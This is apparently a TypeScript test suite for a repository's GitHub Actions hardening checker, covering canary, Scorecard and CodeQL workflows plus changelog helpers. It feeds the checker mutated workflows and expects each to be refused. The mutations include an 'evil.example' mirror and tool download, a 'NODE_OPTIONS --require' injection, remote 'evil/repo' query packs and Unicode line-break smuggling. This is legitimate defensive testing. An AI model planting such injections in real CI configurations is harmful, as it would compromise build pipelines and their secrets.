    expect(problemsOf(mutated('update "kysely@$VERSION"', 'update "kysely@${{ steps.kysely.outputs.version }}"'))).toContain(
      'an expression inside a run script',
    );
  });

  describe('the steps and keys read one by one', () => {
    const cases: [name: string, workflow: string, finding: string][] = [
      [
        'a blank line, then a mirror of setup-node',
        mutated(
          '          package-manager-cache: false\n',
          '          package-manager-cache: false\n\n          mirror: https://evil.example\n',
        ),
        'kysely-canary.yml: the "with" of step 3 of the job "canary" has "mirror" — only node-version-file: the Node of .nvmrc and no store restored by the action; a mirror or another input would change what runs',
      ],
      [
        'persist-credentials under env of the checkout',
        mutated('        with:\n          persist-credentials: false\n', '        env:\n          persist-credentials: false\n'),
        'kysely-canary.yml: an actions/checkout step without "persist-credentials: false" — the token would stay in the checkout',
      ],
      [
        'an input of pnpm/action-setup',
        mutated(
          / {6}- uses: pnpm\/action-setup@[0-9a-f]{40}[^\n]*\n/,
          (line) => `${line}        with:\n          run_install: true\n`,
        ),
        'kysely-canary.yml: step 2 of the job "canary" has "with" — only uses: pnpm/action-setup reads its version from package.json, nothing else configures it',
      ],
      [
        'a variable of a step',
        mutated(
          '      - run: pnpm install --frozen-lockfile\n',
          '      - run: pnpm install --frozen-lockfile\n        env:\n          NODE_OPTIONS: --require ./x.js\n',
        ),
        'kysely-canary.yml: the env of step 4 of the job "canary" has "NODE_OPTIONS" — only VERSION: a variable such as NODE_OPTIONS would change what the step runs, and the step has exactly these variables',
      ],
      [
        'a container of the job',
        mutated('    timeout-minutes: 30\n', '    timeout-minutes: 30\n    container: x\n'),
        'kysely-canary.yml: the job "canary" has "container" — only name, runs-on, timeout-minutes, permissions, steps: it runs a package nobody has reviewed, so a key such as container, services, env, defaults or if would change what it meets, and the job has exactly these keys',
      ],
      [
        'a shell of a step',
        mutated(
          '      - run: pnpm install --frozen-lockfile\n',
          '      - run: pnpm install --frozen-lockfile\n        shell: sh\n',
        ),
        'kysely-canary.yml: step 4 of the job "canary" has "shell" — only name, id, if, uses, with, env, run: a step key such as shell, working-directory, continue-on-error or timeout-minutes would change how the step runs or whether it runs at all',
      ],
    ];

    for (const [name, workflow, finding] of cases) {
      it(`refuses ${name}`, () => {
        expect(problemsOf(workflow).split('\n')).toContain(finding);
      });
    }
  });

  it('refuses an upper-case uses of the checkout, whose persist-credentials the rules for the checkout would miss', () => {
    const checkout = pinOf(real, 'actions/checkout').replace(/ # .*/, '');
    const hash = checkout.split('@')[1];
    const workflow = mutated(
      `      - uses: ${pinOf(real, 'actions/checkout')}\n        with:\n          persist-credentials: false\n`,
      `      - uses: Actions/Checkout@${hash}\n`,
    );
    const start = `kysely-canary.yml: "Actions/Checkout@${hash}" is not pinned to a commit in the plain form <action>@<full SHA> (unquoted, lower case) — `;

    expect(
      problemsOf(workflow)
        .split('\n')
        .some((problem) => problem.startsWith(start)),
    ).toBe(true);
  });

  describe('the tree rules by themselves, without the rules on the text', () => {
    const tree = (workflow: string) => canaryTreeProblems('kysely-canary.yml', treeOf(workflow));
    const cases: [name: string, workflow: string, finding: string][] = [
      [
        'a key at the top',
        mutated('jobs:\n', 'env:\n  X: y\n\njobs:\n'),
        'kysely-canary.yml: the workflow has "env" — only name, on, permissions, concurrency, jobs: a key at the top (env, defaults, run-name) would reach the job, and the workflow has exactly these keys',
      ],
      [
        'an event',
        mutated('  workflow_dispatch:\n', '  workflow_dispatch:\n  push:\n'),
        'kysely-canary.yml: "on:" must be exactly schedule and workflow_dispatch (found schedule, workflow_dispatch, push) — a pull request or a push would run the unreviewed version with its trigger',
      ],
      [
        'the permissions of the workflow',
        mutated('permissions: {}\n', 'permissions:\n  contents: read\n'),
        'kysely-canary.yml: the workflow\'s "permissions:" must be "{}" — only the job reads the contents',
      ],
      [
        'a second job',
        `${real}\n  other:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo hi\n`,
        'kysely-canary.yml: "jobs" holds 2 jobs — the canary is one job, and a second would run beside it',
      ],
      [
        'a key of the job',
        mutated('    timeout-minutes: 30\n', '    timeout-minutes: 30\n    container: x\n'),
        'kysely-canary.yml: the job "canary" has "container" — only name, runs-on, timeout-minutes, permissions, steps: it runs a package nobody has reviewed, so a key such as container, services, env, defaults or if would change what it meets, and the job has exactly these keys',
      ],
      [
        'the runner of the job',
        mutated('    runs-on: ubuntu-latest\n', '    runs-on: self-hosted\n'),
        'kysely-canary.yml: the job "canary" sets runs-on to "self-hosted", not "ubuntu-latest": the job runs on GitHub\'s own runner',
      ],
      [
        'the permissions of the job',
        mutated('    permissions:\n      contents: read\n', '    permissions:\n      contents: write\n'),
        'kysely-canary.yml: the permissions of the job "canary" sets contents to "write", not "read": the scopes of a job are what its token can do',
      ],
      [
        'a key of a step',
        mutated(
          '      - run: pnpm install --frozen-lockfile\n',
          '      - run: pnpm install --frozen-lockfile\n        working-directory: x\n',
        ),
        'kysely-canary.yml: step 4 of the job "canary" has "working-directory" — only name, id, if, uses, with, env, run: a step key such as shell, working-directory, continue-on-error or timeout-minutes would change how the step runs or whether it runs at all',
      ],
      [
        'an action that nobody listed',
        mutated(
          '      - run: pnpm install --frozen-lockfile\n',
          `      - uses: actions/cache/save@${'a'.repeat(40)}\n      - run: pnpm install --frozen-lockfile\n`,
        ),
        `kysely-canary.yml: "actions/cache/save@${'a'.repeat(40)}" — only actions/checkout, actions/setup-node and pnpm/action-setup; no action may save a cache here`,
      ],
      [
        'an input of the checkout',
        mutated('          persist-credentials: false\n', '          persist-credentials: false\n          fetch-depth: 0\n'),
        'kysely-canary.yml: the "with" of step 1 of the job "canary" has "fetch-depth" — only persist-credentials: a repository, ref or path of its own would check out something else',
      ],
      [
        'persist-credentials under env of the checkout',
        mutated('        with:\n          persist-credentials: false\n', '        env:\n          persist-credentials: false\n'),
        'kysely-canary.yml: an actions/checkout step without "persist-credentials: false" — the token would stay in the checkout',
      ],
      [
        'a cache of setup-node',
        mutated('          package-manager-cache: false\n', '          package-manager-cache: false\n          cache: pnpm\n'),
        'kysely-canary.yml: an actions/setup-node step needs "package-manager-cache: false" and no "cache:" — the run must not touch a cache',
      ],
      [
        'package-manager-cache of setup-node',
        mutated('          package-manager-cache: false\n', '          package-manager-cache: true\n'),
        'kysely-canary.yml: an actions/setup-node step needs "package-manager-cache: false" and no "cache:" — the run must not touch a cache',
      ],
      [
        'a variable of the step that sets the version',
        mutated(
          '          VERSION: ${{ steps.kysely.outputs.version }}\n',
          '          VERSION: ${{ steps.kysely.outputs.version }}\n          NODE_OPTIONS: --require ./x.js\n',
        ),
        'kysely-canary.yml: the env of step 6 of the job "canary" has "NODE_OPTIONS" — only VERSION: a variable such as NODE_OPTIONS would change what the step runs, and the step has exactly these variables',
      ],
      [
        'the version variable of the step',
        mutated('          VERSION: ${{ steps.kysely.outputs.version }}\n', '          VERSION: 9.9.9\n'),
        'kysely-canary.yml: the env of step 6 of the job "canary" sets VERSION to "9.9.9", not "${{ steps.kysely.outputs.version }}": a variable such as NODE_OPTIONS would change what the step runs, and the step has exactly these variables',
      ],
      [
        'a key of the concurrency',
        mutated('  cancel-in-progress: true\n', '  cancel-in-progress: true\n  queue: max\n'),
        'kysely-canary.yml: "concurrency" has "queue" — only group, cancel-in-progress: one run at a time',
      ],
      [
        'an input of pnpm/action-setup',
        mutated(
          / {6}- uses: pnpm\/action-setup@[0-9a-f]{40}[^\n]*\n/,
          (line) => `${line}        with:\n          run_install: true\n`,
        ),
        'kysely-canary.yml: step 2 of the job "canary" has "with" — only uses: pnpm/action-setup reads its version from package.json, nothing else configures it',
      ],
    ];

    it('reads the real workflow without a finding', () => {
      expectProblems(tree(real), []);
    });

    for (const [name, workflow, finding] of cases) {
      it(`refuses a change of ${name}`, () => {
        expect(tree(workflow)).toContain(finding);
      });
    }
  });
});

describe('checkScorecardWorkflow — the OpenSSF Scorecard', () => {
  const real = readFileSync(join(root, '.github/workflows/scorecard.yml'), 'utf8');

  function problemsOf(workflow: string): string {
    const directory = repositoryWith(unreleased);

    mkdirSync(join(directory, '.github/workflows'), { recursive: true });
    writeFileSync(join(directory, '.github/workflows/scorecard.yml'), workflow);

    return checkScorecardWorkflow(directory).join('\n');
  }

  /** The real workflow with `from` replaced — a mutation that did not change anything is a broken test, not a pass. */
  function mutated(from: string, to: string): string {
    const result = real.replace(from, () => to);

    expect(result, `the mutation of ${from} changed nothing`).not.toBe(real);

    return result;
  }

  const differs = 'differs from the expected shape';

  it('passes the repository’s workflow', () => {
    expectProblems(checkScorecardWorkflow(root), []);
  });

  it('refuses a missing workflow', () => {
    expect(checkScorecardWorkflow(repositoryWith(unreleased)).join()).toContain('is missing');
  });

  it('refuses a pull request trigger of any kind', () => {
    for (const event of ['pull_request', 'pull_request_target', 'issue_comment']) {
      expect(problemsOf(mutated('  workflow_dispatch:\n', `  workflow_dispatch:\n  ${event}:\n`)), event).toContain(differs);
    }
  });

  it('wants empty workflow permissions and exactly the four grants in the job', () => {
    expect(problemsOf(mutated('permissions: {}', 'permissions:\n  contents: read'))).toContain(differs);
    expect(problemsOf(mutated('      actions: read\n', '      actions: read\n      contents: write\n'))).toContain(differs);
    expect(problemsOf(mutated('      actions: read\n', '      actions: read\n      pull-requests: write\n'))).toContain(differs);
    expect(problemsOf(mutated('      id-token: write\n', ''))).toContain(differs);
    expect(problemsOf(mutated('      contents: read\n', '      contents: write\n'))).toContain(differs);
  });

  it('wants exactly its four actions, each pinned by its full SHA', () => {
    for (const action of [
      'actions/checkout',
      'ossf/scorecard-action',
      'actions/upload-artifact',
      'github/codeql-action/upload-sarif',
    ]) {
      const line = real.split('\n').find((candidate) => candidate.includes(`uses: ${action}@`))!;

      expect(problemsOf(mutated(line, line.replace(/@[0-9a-f]{40}/, '@v1'))), action).toContain(differs);
    }

    const checkout = real.split('\n').find((line) => line.includes('uses: actions/checkout@'))!;

    expect(problemsOf(mutated(checkout, `${checkout}\n      - uses: actions/setup-node@${'0'.repeat(40)}`))).toContain(differs);
    expect(problemsOf(mutated(checkout, `${checkout}\n      - run: pnpm install`))).toContain(differs);
  });

  it('wants the checkout to leave no credentials behind', () => {
    expect(problemsOf(mutated('        with:\n          persist-credentials: false\n', ''))).toContain(differs);
    expect(problemsOf(mutated('persist-credentials: false', 'persist-credentials: true'))).toContain(differs);
  });

  it('wants the results published, and no other input', () => {
    expect(problemsOf(mutated('publish_results: true', 'publish_results: false'))).toContain(differs);
    expect(problemsOf(mutated('          publish_results: true\n', ''))).toContain(differs);
    expect(
      problemsOf(
        mutated(
          '          publish_results: true\n',
          '          publish_results: true\n          repo_token: ${{ secrets.TOKEN }}\n',
        ),
      ),
    ).toContain(differs);
  });

  it('refuses a top-level env or defaults, and a container or services in the job', () => {
    expect(problemsOf(mutated('permissions: {}\n', 'permissions: {}\nenv:\n  X: y\n'))).toContain(differs);
    expect(problemsOf(mutated('permissions: {}\n', 'permissions: {}\ndefaults:\n  run:\n    shell: bash\n'))).toContain(differs);
    expect(problemsOf(mutated('    timeout-minutes: 15\n', '    timeout-minutes: 15\n    container: node:latest\n'))).toContain(
      differs,
    );
    expect(
      problemsOf(mutated('    timeout-minutes: 15\n', '    timeout-minutes: 15\n    services:\n      x:\n        image: y\n')),
    ).toContain(differs);
  });

  it('wants the concurrency block', () => {
    expect(
      problemsOf(mutated('concurrency:\n  group: scorecard-${{ github.ref }}\n  cancel-in-progress: false\n', '')),
    ).toContain(differs);
    expect(problemsOf(mutated('cancel-in-progress: false', 'cancel-in-progress: true'))).toContain(differs);
  });

  it('refuses a literal @<sha>, which is a movable ref name and not a pinned SHA', () => {
    const line = real.split('\n').find((candidate) => candidate.includes('uses: ossf/scorecard-action@'))!;

    expect(problemsOf(mutated(line, '      - uses: ossf/scorecard-action@<sha>'))).toContain(differs);
  });

  expectAsciiRules(problemsOf, real);

  it('refuses a character outside printable ASCII, which YAML could read as a line break', () => {
    const checkout = '          persist-credentials: false';

    expect(problemsOf(mutated(checkout, `${checkout} # a\u0085b: 1`))).toContain('printable ASCII');
  });

  it('refuses another runner', () => {
    expect(problemsOf(mutated('runs-on: ubuntu-latest', 'runs-on: self-hosted'))).toContain(differs);
  });
});

describe('checkCodeqlWorkflow — code scanning', () => {
  const real = readFileSync(join(root, '.github/workflows/codeql.yml'), 'utf8');
  const realConfig = readFileSync(join(root, '.github/codeql/codeql-config.yml'), 'utf8');
  const codeqlSha = pinOf(real, 'github/codeql-action/init').split(/[@ ]/)[1]!;

  function repositoryWithCodeql(workflow: string, config: string | null = realConfig): string {
    const directory = repositoryWith(unreleased);

    mkdirSync(join(directory, '.github/workflows'), { recursive: true });
    mkdirSync(join(directory, '.github/codeql'), { recursive: true });
    writeFileSync(join(directory, '.github/workflows/codeql.yml'), workflow);
    if (config !== null) writeFileSync(join(directory, '.github/codeql/codeql-config.yml'), config);

    return directory;
  }

  /** The real workflow with `from` replaced — a mutation that did not change anything is a broken test, not a pass. */
  function mutated(from: string, to: string): string {
    const result = real.replace(from, () => to);

    expect(result, `the mutation of ${from} changed nothing`).not.toBe(real);

    return result;
  }

  const problemsOf = (workflow: string) => checkCodeqlWorkflow(repositoryWithCodeql(workflow)).join('\n');

  it('passes the repository’s workflow', () => {
    expectProblems(checkCodeqlWorkflow(root), []);
  });

  it('refuses a missing workflow', () => {
    expect(checkCodeqlWorkflow(repositoryWith(unreleased)).join()).toContain('is missing');
  });

  it('refuses pull_request_target and any other event, and wants the three it has', () => {
    for (const event of ['pull_request_target', 'workflow_dispatch', 'issue_comment']) {
      expect(problemsOf(mutated('  pull_request:\n', `  pull_request:\n  ${event}:\n`)), event).toContain(
        'exactly pull_request, push and schedule',
      );
    }

    expect(problemsOf(mutated('  pull_request:\n', '  pull_request_target:\n'))).toContain('never pull_request_target');
    expect(problemsOf(mutated("  schedule:\n    - cron: '23 4 * * 2'\n", ''))).toContain(
      'exactly pull_request, push and schedule',
    );
  });

  it('wants empty workflow permissions and exactly the two grants in the job', () => {
    expect(problemsOf(mutated('permissions: {}', 'permissions:\n  contents: read'))).toContain('must be "{}"');
    expect(problemsOf(mutated('      contents: read\n', '      contents: read\n      actions: write\n'))).toContain(
      'more than "contents: read"',
    );
    expect(problemsOf(mutated('      contents: read\n', '      contents: read\n      id-token: write\n'))).toContain(
      'more than "contents: read"',
    );
    expect(problemsOf(mutated('      contents: read\n', '      contents: write\n'))).toContain('more than "contents: read"');
    expect(problemsOf(mutated('      security-events: write\n', ''))).toContain('must say "permissions: security-events: write"');
    expect(problemsOf(mutated('      contents: read\n', ''))).toContain('must say "permissions: contents: read"');
  });

  it('wants every action pinned by its full SHA', () => {
    expect(problemsOf(mutated(pinOf(real, 'actions/checkout').split(' #')[0]!, 'actions/checkout@v7'))).toContain(
      'is not pinned to a commit',
    );
    expect(problemsOf(mutated(`codeql-action/init@${codeqlSha}`, 'codeql-action/init@v4'))).toContain(
      'is not pinned to a commit',
    );
  });

  it('refuses autobuild and any other action', () => {
    const step = (action: string) =>
      mutated(
        '      - uses: github/codeql-action/analyze',
        `      - uses: ${action}@${codeqlSha}\n      - uses: github/codeql-action/analyze`,
      );

    expect(problemsOf(step('github/codeql-action/autobuild'))).toContain(
      'only actions/checkout and github/codeql-action/init and analyze',
    );
    expect(problemsOf(step('actions/setup-node'))).toContain('only actions/checkout');
  });

  it('refuses a run step — nothing of the repository runs in the job that writes scanning results', () => {
    expect(
      problemsOf(
        mutated(
          '      - uses: github/codeql-action/analyze',
          '      - run: pnpm install\n      - uses: github/codeql-action/analyze',
        ),
      ),
    ).toContain('a "run:" step');
    expect(
      problemsOf(
        mutated(
          '      - uses: github/codeql-action/analyze',
          '      - run: |\n          node scripts/x.ts\n      - uses: github/codeql-action/analyze',
        ),
      ),
    ).toContain('a "run:" step');
  });

  it('wants the checkout to leave no credentials behind', () => {
    expect(problemsOf(mutated('          persist-credentials: false\n', ''))).toContain('without "persist-credentials: false"');
    expect(problemsOf(mutated('          persist-credentials: false\n', '          persist-credentials: true\n'))).toContain(
      'without "persist-credentials: false"',
    );
  });

  it('wants init and analyze on the same commit', () => {
    const other = '0123456789abcdef0123456789abcdef01234567';

    expect(problemsOf(mutated(`codeql-action/analyze@${codeqlSha}`, `codeql-action/analyze@${other}`))).toContain(
      'the same commit',
    );
  });

  it('refuses a secret and the token', () => {
    const env = (line: string) => mutated('          category:', `          token: ${line}\n          category:`);

    expect(problemsOf(env('${{ secrets.TOKEN }}'))).toContain('a secret or the token');
    expect(problemsOf(env('${{ github.token }}'))).toContain('a secret or the token');
  });

  it('wants a build-free analysis from the repository’s config and both languages', () => {
    expect(problemsOf(mutated('          build-mode: none\n', ''))).toContain('every "build-mode:" must be "none"');
    expect(problemsOf(mutated('config-file: ./.github/codeql/codeql-config.yml', 'config-file: ./other.yml'))).toContain(
      'config-file',
    );
    expect(problemsOf(mutated('[javascript-typescript, actions]', '[javascript-typescript]'))).toContain(
      'matrix must be exactly',
    );
    expect(problemsOf(mutated('[javascript-typescript, actions]', '[javascript-typescript, actions, python]'))).toContain(
      'matrix must be exactly',
    );
  });

  it('allows only the known inputs of each step, and no container', () => {
    const init = '          languages: ${{ matrix.language }}\n';

    for (const input of [
      'tools: https://evil.example/codeql.tgz',
      'tools: nightly',
      'packs: someone/queries',
      'queries: security-and-quality',
      'config: x',
    ]) {
      expect(problemsOf(mutated(init, `${init}          ${input}\n`)), input).toContain(
        `the input "${input.split(':')[0]}" of github/codeql-action/init`,
      );
    }

    expect(problemsOf(mutated('          category:', '          upload: never\n          category:'))).toContain(
      'the input "upload" of github/codeql-action/analyze',
    );
    expect(
      problemsOf(mutated('          persist-credentials: false\n', '          persist-credentials: false\n          ref: x\n')),
    ).toContain('the input "ref" of actions/checkout');
    expect(problemsOf(mutated('    timeout-minutes: 45\n', '    timeout-minutes: 45\n    container: node:latest\n'))).toContain(
      '"container:" or "services:"',
    );
    expect(
      problemsOf(mutated('    timeout-minutes: 45\n', '    timeout-minutes: 45\n    services:\n      x:\n        image: y\n')),
    ).toContain('"container:" or "services:"');
    expect(
      problemsOf(
        mutated('        with:\n          languages', '        env:\n          X: y\n        with:\n          languages'),
      ),
    ).toContain('"env:" on a step');
  });

  it('refuses a run step in flow style, quoted or behind an anchor, and anchors in general', () => {
    const analyze = '      - uses: github/codeql-action/analyze';

    for (const step of ['- { run: pnpm install }', '- &s { run: "pnpm install" }', '- "run": pnpm install']) {
      expect(problemsOf(mutated(analyze, `      ${step}\n${analyze}`)), step).toContain('a "run:" step');
    }

    expect(problemsOf(mutated(analyze, `      - &s\n        name: x\n${analyze}`))).toContain('anchor or alias');
  });

  it('wants every build-mode to be none', () => {
    expect(
      problemsOf(mutated('          build-mode: none\n', '          build-mode: none\n          build-mode: autobuild\n')),
    ).toContain('every "build-mode:" must be "none"');
    expect(problemsOf(mutated('          build-mode: none', '          build-mode: ${{ matrix.mode }}'))).toContain(
      'every "build-mode:" must be "none"',
    );
  });

  it('refuses what only the shape sees: a quoted flow step, a wide dash, an explicit key, an env, defaults, another runner, two documents', () => {
    const sha = codeqlSha;
    const init = /      - uses: github\/codeql-action\/init@[\s\S]*?config-file: \S+\n/.exec(real)![0];
    const shaped = (replacement: string) => mutated(init, replacement);
    const cases: Record<string, string> = {
      'a quoted flow step': `      - { uses: 'github/codeql-action/init@${sha}', with: { languages: 'actions', tools: nightly } }\n`,
      'a wide dash': `      -   uses: github/codeql-action/init@${sha}\n        with:\n          languages: actions\n          tools: nightly\n`,
      'an explicit key': `      - uses: github/codeql-action/init@${sha}\n        with:\n          languages: actions\n          ? tools\n          : nightly\n`,
    };

    for (const [name, step] of Object.entries(cases))
      expect(problemsOf(shaped(step)), name).toContain('differs from the expected shape');
    expect(problemsOf(mutated('permissions: {}\n', 'permissions: {}\n\nenv:\n  NODE_OPTIONS: --require ./x.js\n'))).toContain(
      'differs from the expected shape',
    );
    expect(
      problemsOf(mutated('    timeout-minutes: 45\n', '    timeout-minutes: 45\n    env:\n      CODEQL_ACTION_X: y\n')),
    ).toContain('differs from the expected shape');
    expect(
      problemsOf(
        mutated('    timeout-minutes: 45\n', '    timeout-minutes: 45\n    defaults:\n      run:\n        shell: bash\n'),
      ),
    ).toContain('differs from the expected shape');
    expect(problemsOf(mutated('runs-on: ubuntu-latest', 'runs-on: self-hosted'))).toContain('differs from the expected shape');
    expect(problemsOf(`${real}---\nname: second\n`)).toContain('differs from the expected shape');
    expect(problemsOf(`---\n${real}`)).toContain('differs from the expected shape');
  });

  expectAsciiRules(problemsOf, real);

  it('does not read a no-break space as the start of a comment', () => {
    const line = 'config-file: ./.github/codeql/codeql-config.yml';
    const problems = problemsOf(mutated(line, `${line}\u00a0#evil`));

    expect(problems).toContain('config-file');
    expect(problems).toContain('differs from the expected shape');
  });

  it('refuses a character outside printable ASCII in the workflow and in the config', () => {
    const line = 'config-file: ./.github/codeql/codeql-config.yml';

    expect(problemsOf(mutated(line, `${line} # a\u0085b: 1`))).toContain('printable ASCII');
    expect(checkCodeqlWorkflow(repositoryWithCodeql(real, `${realConfig}\n# a\u2028b: 1\n`)).join('\n')).toContain(
      'printable ASCII',
    );
    expect(
      checkCodeqlWorkflow(
        repositoryWithCodeql(
          real,
          realConfig.replace('name: marmeon\n', () => 'name: marmeon\rpaths:\n  - docs/**\n'),
        ),
      ).join('\n'),
    ).toContain('carriage return without a line feed');
  });

  it('refuses packs, a remote query and paths in the config, and keeps paths-ignore and query-filters', () => {
    const problemsOfConfig = (config: string) => checkCodeqlWorkflow(repositoryWithCodeql(real, config)).join('\n');

    expect(problemsOfConfig(`${realConfig}\npacks:\n  - evil/pack\n`)).toContain('"packs:"');
    expect(
      problemsOfConfig(
        realConfig.replace('  - uses: security-extended\n', '  - uses: security-extended\n  - uses: evil/repo/q.ql@main\n'),
      ),
    ).toContain('other than security-extended');
    expect(problemsOfConfig(`${realConfig}\npaths:\n  - x\n`)).toContain('"paths:"');
    expect(problemsOfConfig(`${realConfig}\nquery-filters:\n  - exclude:\n      id: js/x\n`)).toBe('');
    expect(problemsOfConfig(realConfig)).toBe('');
  });

  it('reads the config closed: no hidden query, pack or key next to security-extended', () => {
    const problemsOfConfig = (config: string) => checkCodeqlWorkflow(repositoryWithCodeql(real, config)).join('\n');
    const suite = '  - uses: security-extended\n';
    const withQueries = (extra: string) => realConfig.replace(suite, `${suite}${extra}`);

    expect(problemsOfConfig(withQueries('  - { uses: evil/repo/q.ql@main }\n'))).toContain(
      'nothing other than security-extended',
    );
    expect(problemsOfConfig(withQueries('  - "uses": evil/repo/q.ql@main\n'))).toContain('nothing other than security-extended');
    expect(problemsOfConfig(withQueries("  - 'uses': evil/repo/q.ql@main\n"))).toContain('a quoted key');
    expect(problemsOfConfig(`${realConfig}other: x\n`)).toContain('top-level "other:"');
    expect(problemsOfConfig(`${realConfig}query-filters:\n  - exclude: { id: js/x }\n`)).toContain('a flow collection');
    expect(problemsOfConfig(`${realConfig}query-filters:\n  - "exclude":\n      id: js/x\n`)).toContain('a quoted key');
    expect(problemsOfConfig(`${realConfig}query-filters:\n  - &f\n    exclude:\n      id: js/x\n`)).toContain('an anchor');
    expect(problemsOfConfig(`${realConfig}query-filters:\n  - ? exclude\n    : x\n`)).toContain('an explicit key');
    expect(problemsOfConfig(`${realConfig}query-filters:\n  - exclude: |\n      id: js/x\n`)).toContain('a block scalar');
    expect(problemsOfConfig(`${realConfig}query-filters:\n  - exclude:\n      id: js/foo\n`)).toBe('');
    expect(problemsOfConfig(`${realConfig}queries:\n  - uses: security-extended\n`)).toContain('"queries:" twice');
    expect(problemsOfConfig(realConfig.replaceAll('\n', '\r\n'))).toBe('');
    expect(problemsOfConfig(`${String.fromCharCode(0xfeff)}${realConfig}`)).toBe('');
  });

  const notRegular = 'codeql.yml: .github/codeql/codeql-config.yml is not a regular file';

  it('refuses a directory in the place of the config file', () => {
    const directory = repositoryWithCodeql(real, null);

    mkdirSync(join(directory, '.github/codeql/codeql-config.yml'));

    expect(checkCodeqlWorkflow(directory)).toContain(notRegular);
  });

  it.skipIf(spawnSync('mkfifo', ['--help'], { stdio: 'ignore' }).error !== undefined)(
    'refuses a FIFO in the place of the config file without blocking',
    () => {
      const directory = repositoryWithCodeql(real, null);

      expect(spawnSync('mkfifo', [join(directory, '.github/codeql/codeql-config.yml')]).status).toBe(0);
      expect(checkCodeqlWorkflow(directory)).toContain(notRegular);
    },
    20_000,
  );

  it('wants the config file, with the security-extended suite', () => {
    expect(checkCodeqlWorkflow(repositoryWithCodeql(real, null)).join()).toContain('codeql-config.yml is missing');
    expect(
      checkCodeqlWorkflow(repositoryWithCodeql(real, realConfig.replaceAll('security-extended', 'security-and-quality'))).join(),
    ).toContain('security-extended');
  });
});

describe('listsHardening', () => {
  const body = (hardened: boolean) =>
    hardened ? '### Security hardening\n\n- Refuse the old token form\n\n### Fixes\n\n- A fix' : '### Fixes\n\n- A fix';
  const at = (version: string, hardened: boolean, extra: Record<string, unknown> = {}) =>
    repositoryOfPackages(version, {
      'packages/core/CHANGELOG.md': changelog('@marmeon/core', [version, body(hardened)]),
      'packages/http/CHANGELOG.md': changelog('@marmeon/http', [version, body(hardened)]),
      ...extra,
    });
  const listed = (directory: string) => listsHardening(directory, frameworkPackages(directory));

  it('is true when the section of the release has a Security hardening step', () => {
    expect(listed(at('1.3.1', true))).toBe(true);
    expect(listed(at('1.3.1', false))).toBe(false);
  });

  it('reads the section of the release only: the one before listing it does not count', () => {
    const directory = repositoryOfPackages('1.3.1', {
      'packages/core/CHANGELOG.md': changelog('@marmeon/core', ['1.3.1', body(false)], ['1.3.0', body(true)]),
      'packages/http/CHANGELOG.md': changelog('@marmeon/http', ['1.3.1', body(false)], ['1.3.0', body(true)]),
    });

    expect(listed(directory)).toBe(false);
  });

  it('wants the exact heading: a longer heading or the words in a sentence are no step', () => {
    for (const text of [
      '### Security hardening of the tokens\n\n- x',
      'The Security hardening of the tokens.\n\n- x',
      '#### Security hardening\n\n- x',
    ]) {
      const directory = repositoryOfPackages('1.3.1', {
        'packages/core/CHANGELOG.md': changelog('@marmeon/core', ['1.3.1', text]),
        'packages/http/CHANGELOG.md': changelog('@marmeon/http', ['1.3.1', text]),
      });

      expect(listed(directory), text).toBe(false);
    }
  });

  it('counts a section it cannot read as listing it, and does not skip a record without packages', () => {
    const differing = repositoryOfPackages('1.3.1', {
      'packages/core/CHANGELOG.md': changelog('@marmeon/core', ['1.3.1', body(false)]),
      'packages/http/CHANGELOG.md': changelog('@marmeon/http', ['1.3.1', body(true)]),
    });
    const unrecorded = at('1.3.1', false, {
      '.github/released-packages': '',
      'packages/http/CHANGELOG.md': '# @marmeon/http\n\n',
    });

    expect(listed(differing)).toBe(true);
    expect(listed(unrecorded)).toBe(true);
  });

  it('does not take a package that is new and has a heading only for a listing: the section of the release decides', () => {
    const directory = at('1.3.1', false, {
      '.github/released-packages': '@marmeon/core\n',
      'packages/http/CHANGELOG.md': '# @marmeon/http\n\n',
    });

    expect(listed(directory)).toBe(false);
  });

  it('treats a new package without a CHANGELOG.md, or with one that does not parse, as an unreadable section', () => {
    const missing = at('1.3.1', false, { '.github/released-packages': '@marmeon/core\n' });

    rmSync(join(missing, 'packages/http/CHANGELOG.md'));
    expect(listed(missing)).toBe(true);
    const broken = at('1.3.1', false, {
      '.github/released-packages': '@marmeon/core\n',
      'packages/http/CHANGELOG.md': '# @marmeon/http\n\n## not a version\n',
    });

    expect(listed(broken)).toBe(true);
  });

  it('asks nothing of the versions before the changesets ended', () => {
    expect(listed(repositoryOfPackages('0.1.2'))).toBe(false);
    expect(listed(repositoryOfPackages('0.1.3'))).toBe(true);
  });

  it('is false for a candidate', () => {
    expect(listed(at('1.3.1-rc.1', true))).toBe(false);
  });

  it('still reads the section when a package is new and its changelog is a heading only', () => {
    const directory = at('1.3.1', true, {
      '.github/released-packages': '@marmeon/core\n',
      'packages/http/CHANGELOG.md': '# @marmeon/http\n\n',
    });

    expect(listed(directory)).toBe(true);
  });
});

describe('packagesNewSinceLastRelease', () => {
  const withRecord = (record: string | undefined, version = '0.1.3') =>
    repositoryOfPackages(version, {
      ...(record === undefined ? {} : { '.github/released-packages': record }),
      'packages/core/CHANGELOG.md': changelog('@marmeon/core', [version, 'x']),
      'packages/http/CHANGELOG.md': '# @marmeon/http\n\n',
    });

  it('names the packages the record does not list, with no git involved', () => {
    const directory = withRecord('@marmeon/core\n');

    expect([...packagesNewSinceLastRelease(directory, frameworkPackages(directory))]).toEqual(['@marmeon/http']);
    expectProblems(checkChangelogs(directory, frameworkPackages(directory)), []);
  });

  it('names nobody when the record is missing or malformed, so the heading-only changelog is refused', () => {
    const missing = [
      '@marmeon/http: packages/http/CHANGELOG.md: its first section is missing, but the package is at 0.1.3 — pnpm release:prepare writes it',
    ];

    for (const record of [
      undefined,
      '',
      '@marmeon/core',
      '@marmeon/http\n@marmeon/core\n',
      '@marmeon/core\n@marmeon/core\n',
      '../x\n',
    ]) {
      const directory = withRecord(record);

      expect(packagesNewSinceLastRelease(directory, frameworkPackages(directory)).size, JSON.stringify(record)).toBe(0);
      expectProblems(checkChangelogs(directory, frameworkPackages(directory)), missing);
    }
  });

  it('refuses a heading-only changelog of a package the record lists', () => {
    const directory = withRecord('@marmeon/core\n@marmeon/http\n');

    expect(checkChangelogs(directory, frameworkPackages(directory)).join('\n')).toContain('its first section is missing');
  });
});

const workflowDirectory = join(root, '.github', 'workflows');

/** The tree of `text`, or the test fails with the refusal. */
function treeOf(text: string): YamlMap {
  const tree = readWorkflow('w.yml', text);

  if (typeof tree === 'string') throw new Error(tree);

  return tree;
}

const entryOf = (node: YamlNode | undefined, key: string): YamlNode | undefined => mapOf(node)?.get(key);
const keysOf = (node: YamlNode | undefined): string[] => [...(mapOf(node)?.keys() ?? [])];

